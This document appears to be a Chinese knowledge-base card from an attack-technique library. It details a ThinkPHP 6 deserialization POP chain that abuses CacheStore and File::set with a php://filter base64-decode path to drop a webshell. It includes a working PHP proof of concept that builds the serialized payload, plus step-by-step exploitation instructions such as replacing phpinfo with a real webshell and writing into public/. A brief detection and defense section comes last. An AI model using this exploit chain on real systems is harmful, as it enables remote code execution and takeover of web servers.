---
id: web-php-deserialization-thinkphp6-cachestore-file-set-filter-base64-webshell
title: ThinkPHP 6 CacheStore → think\cache\driver\File::set：php://filter write=convert.base64-decode 绕过文件头包裹写 WebShell
type: scenario
domain: web
path: web/php/deserialization
technique: thinkphp6-cachestore-file-set-filter-base64-webshell
tags:
- php
- thinkphp
- deserialization
- pop-chain
- flysystem
- cache
- file-write
- php-filter
- webshell
- base64
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
affected_versions: ThinkPHP 6.0（原文分析/演示版本）
verification:
  verified_by: verifier-V873
  verified_at: '2026-11-16T19:55:48+08:00'
  notes: 已对照 9844 原文与 img/17-28 逐项核对：AbstractCache::__destruct 在 !autosave 时 save()（img17）、CacheStore::save→getForStorage→store->set(key,contents,expire)（img18/19/22）、getForStorage=json_encode([cleaned,complete])（img19，部分版本含 expire）、cleanContents（img20）、File::set 的 getCacheKey→serialize(trim)→拼接 <?php//%012d + exit();?> 头→file_put_contents（img23/24/26/27）、getCacheKey=options[path].hash(name).'.php'（img27/28-2），exp 的 options/path=php://filter/write=convert.base64-decode/resource= 与 complete=aaaPD9... 及实际生成 c4ca4238a0b923820dcc509a6f75849b.php（乱码+<?php phpinfo();，img28）均与原文一致；已把一句话中的 <?php phpinfo();?> 修正为截图实际的 <?php phpinfo();。已按原文标题/演示环境设置 affected_versions=ThinkPHP 6.0（原文分析/演示版本）。dedup：top 候选 flysystem-adapter-cache-webshell 为 Adapter::save→Local::write 直接落盘，无 File::set 文件头与 base64 过滤器，sink 不同；TP5 Windows→Pivot→Output→File::set 卡为同 sink 但不同前缀链；均非同链；dup-scan 未覆盖本卡。POP1/POP2/POP4 skipped 理由对应的既有卡均已确认存在（同篇另两条链已由既有卡覆盖）。未验证点：未本地复跑 exp。needs_extraction=false。
url: /docs/web/php/deserialization/web-php-deserialization-thinkphp6-cachestore-file-set-filter-base64-webshell/
draft: false
kb_aliases:
- TP6 POP3
- CacheStore 写马
- File::set php://filter
- TP6 反序列化写 shell
- convert.base64-decode 落马
- ThinkPHP 6 CacheStore File set
---

## 一句话结论

ThinkPHP 6 的 `League\Flysystem\Cached\Storage\AbstractCache::__destruct()` 在 `autosave=false` 时调用子类 `CacheStore::save()`，后者把 `json_encode` 后的缓存内容交给 `$this->store->set()`；把 store 设为 `think\cache\driver\File` 并预置 `options['path'] = 'php://filter/write=convert.base64-decode/resource='`，`File::set()` 最终执行 `file_put_contents(php://filter/.../<md5(key)>.php, "<?php //000… exit();?>\n" . json_content)`，写入流经 base64-decode 过滤器后，框架强加的 `<?php //… exit();?>` 包裹被解码/丢弃，JSON 中夹带的 base64 片段还原为 `<?php phpinfo();` 落到 Web 目录，形成可执行 WebShell。

## 原理

- **入口与 POP2 相同**：`AbstractCache::__destruct()` 只在 `!$this->autosave` 时调 `$this->save()`；`CacheStore::save()`（`vendor/topthink/framework/src/think/filesystem/CacheStore.php`）执行 `$contents = $this->getForStorage();` 后调用 `$this->store->set($this->key, $contents, $this->expire);`。`store`、`key`、`expire` 都是可反序列化赋值的 protected 属性。
- **内容构造**：`getForStorage()` 返回 `json_encode([$cleaned, $this->complete])`（不同版本可能还含 `expire`）；`cleanContents()` 只对数组元素做 `array_intersect_key`，所以 `complete` 或一维 `cache` 都可以承载任意字符串。把 base64 编码的 PHP 放进 `complete`，前面加 `aaa` 之类补齐字符，得到包含有效 base64 片段的 JSON。
- **sink 切到 File::set 的写文件**：store 设为 `think\cache\driver\File` 后，`set($name,$value,$expire)` 先 `getExpireTime`、再 `getCacheKey($name)` 生成文件名，然后 `$data = $this->serialize($value)`（`options['serialize']=['trim']` 时等价 `trim($contents)`），再拼上框架固定头 `"<?php\n//" . sprintf('%012d', $expire) . "\n exit();?>\n"`，最后 `file_put_contents($filename, $data)`。
- **文件名可控且可加伪协议**：`getCacheKey()` 返回 `$this->options['path'] . $name . '.php'`，其中 `$name` 先按 `options['hash_type']` 哈希、可选 `cache_subdir`/`prefix` 处理。把 `path` 设为 `php://filter/write=convert.base64-decode/resource=` 后，最终文件名就是 `php://filter/write=convert.base64-decode/resource=<hash>.php`，资源部分落在当前工作目录（ThinkPHP 项目根）。
- **为什么 php://filter 能绕过文件头**：`File::set` 强加的文件头 `<?php\n//000000…\n exit();?>` 会被 base64-decode 过滤器当作输入流处理——其中的非 base64 字符被跳过，可解码字符转成垃圾字节；过滤器输出里不再存在原样的 `exit();?>`，同时 JSON 中夹带的有效 base64 段被解码成 `<?php phpinfo();`。PHP 解析生成文件时看到的是一段乱码后跟可执行 PHP 标签，`exit()` 已被破坏，payload 正常执行。文章截图中的生成文件正是乱码前缀 + `<?php phpinfo();`。
- **为什么必须带对齐前缀**：base64 解码按 4 字符一组，JSON/文件头里的字符会污染对齐；在 `PD9waHA...` 前加 `aaa` 等补齐字符，保证 payload 段落在正确的 4 字符边界上被完整解码。
- **与 POP2 的区别**：POP2 把 `options['serialize']` 设为 `system` 走变量函数执行；本链不改 serialize 函数，而是利用 `File::set` 固定的 `file_put_contents` sink 与可注入伪协议的文件名，直接落马，无需命令执行回显。

## 触发条件

- 目标 ThinkPHP 6 且 vendor 中存在 `league/flysystem-cached-adapter`（`AbstractCache`、`CacheStore`）与 `think\cache\driver\File`。
- 存在可控 `unserialize` 入口且未限制 `allowed_classes`。
- PHP 允许 `php://filter` 与 `convert.base64-decode` 过滤器（默认开启），Web 进程对当前目录有写权限。
- 写入目录可被 HTTP 访问或可预测路径。

## 利用步骤

1. 构造 `CacheStore`：`autosave=false`、`store=new think\cache\driver\File`、`key='1'`、`expire=1`，`File` 的 `options` 设 `serialize=['trim']`、`hash_type='md5'`、`cache_subdir=0`、`prefix=0`、`path='php://filter/write=convert.base64-decode/resource='`；在 `complete` 中放入 `aaa` + base64 的 PHP（如 `aaaPD9waHAgcGhwaW5mbygpOw==`）。
2. `serialize` 后 urlencode，提交到反序列化入口。
3. `__destruct` 触发后，项目根目录生成 `<md5(key)>.php`（article 示例 `c4ca4238a0b923820dcc509a6f75849b.php`），内容为乱码前缀 + `<?php phpinfo();`。
4. 访问该文件验证执行；替换 base64 内容为实际 WebShell。
5. 若根目录不可写，把 `path` 的 resource 部分指到可写且可访问目录（如 `php://filter/write=convert.base64-decode/resource=public/`），或利用 `cache_subdir`/`prefix` 调整路径。

## PoC

```php
<?php
namespace League\Flysystem\Cached\Storage{
    abstract class AbstractCache
    {
        protected $autosave = false;
        protected $complete = "aaaPD9waHAgcGhwaW5mbygpOw==";
    }
}
namespace think\filesystem{
    use League\Flysystem\Cached\Storage\AbstractCache;
    class CacheStore extends AbstractCache
    {
        protected $key = "1";
        protected $store;
        public function __construct($store=""){ $this->store = $store; }
    }
}
namespace think\cache{
    abstract class Driver
    {
        protected $options = ["serialize"=>["trim"],"expire"=>1,"prefix"=>0,"hash_type"=>"md5","cache_subdir"=>0,"path"=>"php://filter/write=convert.base64-decode/resource=","data_compress"=>0];
    }
}
namespace think\cache\driver{
    use think\cache\Driver;
    class File extends Driver{}
}
namespace{
    $file = new think\cache\driver\File();
    $cache = new think\filesystem\CacheStore($file);
    echo urlencode(serialize($cache));
}
```

写入效果（项目根目录 `<md5(1)>.php`）：乱码前缀 + `<?php phpinfo();`，文章截图确认可生成。

## 变体与关联

- **内容载体变体**：base64 放 `cache` 一维数组同样可行；过滤器的资源路径可用 `path` 或 `cache_subdir`/`prefix` 调整到 `public/` 等可访问目录。
- **同前缀另一 sink**：`options['serialize']=['system']` 走变量函数执行（POP2），见 `web-php-deserialization-thinkphp6-flysystem-cachestore-serialize-system-rce`。
- **同 sink 另一前缀**：ThinkPHP 5.0 的 Windows→Pivot→Output→File::set 链也用 `php://filter` 死亡绕过写马，见 `web-php-deserialization-thinkphp50-windows-pivot-output-file-set-webshell`；本卡是 TP6 CacheStore 前缀 + 同一 File::set 写文件 sink。
- **关联**：`web-php-deserialization-flysystem-adapter-cache-webshell`（同组件 Adapter::write 直接 `file_put_contents`，无需 base64 过滤）。
- **边界**：`php://filter` 被禁用/`open_basedir`/`disable_functions` 影响、写入目录不可写或不可访问、目标版本移除 flysystem-cached-adapter 时失效；`file_put_contents` 的 `allow_url_include` 不相关（这里是写，不是 include）。

## 检测与防御

- **检测**：反序列化参数出现 `think\filesystem\CacheStore`、`think\cache\driver\File`、`php://filter/write=convert.base64-decode`；Web 根目录/可写目录出现以 `<?php //` + 12 位数字 + `exit();?>` 转换为乱码开头的 `.php` 文件；文件内容含 `PD9waHA` 等 base64 特征或被访问执行。
- **防御**：`unserialize` 使用 `allowed_classes` 白名单（禁止 `think\*` 与 `League\Flysystem\*`）；升级并移除 `league/flysystem-cached-adapter`；限制 `php://filter` 写路径与 `open_basedir`；Web 目录与缓存目录分离、缓存目录禁止 PHP 解析；监控缓存路径出现伪协议。
- **响应**：发现生成文件后按访问日志定位投递请求与来源，清理文件并审查 `unserialize` 入口。
